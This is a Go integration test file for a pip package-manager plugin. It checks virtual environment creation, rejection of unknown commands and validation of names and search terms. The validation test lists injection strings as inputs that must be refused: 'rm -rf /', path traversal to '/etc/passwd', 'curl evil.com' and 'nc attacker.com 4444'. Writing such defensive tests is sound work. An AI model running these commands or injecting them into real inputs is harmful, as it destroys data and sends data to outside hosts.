//go:build integration

package main_test

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-pip"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Pip Package Manager Integration Tests", Label("integration"), func() {
	var (
		plugin *main.PipPlugin
		tmpDir string
	)

	BeforeEach(func() {
		var err error
		tmpDir, err = os.MkdirTemp("", "pip-integration-test-")
		Expect(err).NotTo(HaveOccurred())
		plugin = main.NewPipPlugin()
	})

	AfterEach(func() {
		if tmpDir != "" {
			_ = os.RemoveAll(tmpDir)
		}
	})

	Describe("Virtual Environment Management", func() {
		It("should create a virtual environment with default name", func() {
			if exec.Command("python3", "-c", "import ensurepip").Run() != nil {
				Skip("requires python3 with its venv module")
			}

			originalDir, _ := os.Getwd()
			defer func() { _ = os.Chdir(originalDir) }()
			Expect(os.Chdir(tmpDir)).To(Succeed())

			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("create-venv").Build())
			Expect(err).ToNot(HaveOccurred())
			Expect(filepath.Join(tmpDir, "venv", "bin", "pip")).To(BeAnExistingFile())
		})

		It("should validate virtual environment names", func() {
			dangerousNames := []string{
				"../../../dangerous",
				"/etc/passwd",
				"name; rm -rf /",
				"name && curl evil.com",
				"name | nc attacker.com 4444",
				"name`whoami`",
				"name$(rm -rf /)",
				"name\nrm -rf /",
			}

			for _, name := range dangerousNames {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("create-venv").Settings(map[string]any{"name": name}).Build())
				Expect(err).To(MatchError(ContainSubstring("invalid")))
			}
		})
	})

	Describe("Package Operations", func() {
		It("should require package name for is-installed", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandIsInstalled).Build())
			Expect(err).To(MatchError(ContainSubstring("no package specified")))
		})

		It("should require search term for search", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("search").Build())
			Expect(err).To(MatchError(ContainSubstring("no search term specified")))
		})

		It("should reject dangerous search terms", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, pipPkgReq("search", "term; rm -rf /"))
			Expect(err).To(MatchError(ContainSubstring("invalid")))
		})

		It("should reject unknown commands", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("unknown-command").Build())
			Expect(err).To(MatchError(ContainSubstring("unknown command")))
		})
	})
})
